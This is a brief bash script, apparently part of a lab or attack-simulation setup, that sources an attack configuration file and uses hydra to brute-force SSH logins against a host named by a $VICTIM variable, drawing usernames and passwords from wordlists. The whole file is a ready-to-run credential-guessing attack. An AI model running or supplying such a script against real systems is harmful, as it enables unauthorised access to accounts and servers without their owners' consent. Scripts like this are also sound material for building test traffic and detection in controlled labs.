#!/usr/bin/env bash
#ssh brute force, fake users
source /attacks/00-config.sh
set -x
hydra -L "$WORDLISTS/users.txt" -P "$WORDLISTS/passwords.txt" -t 4 -f -I "ssh://$VICTIM" || true
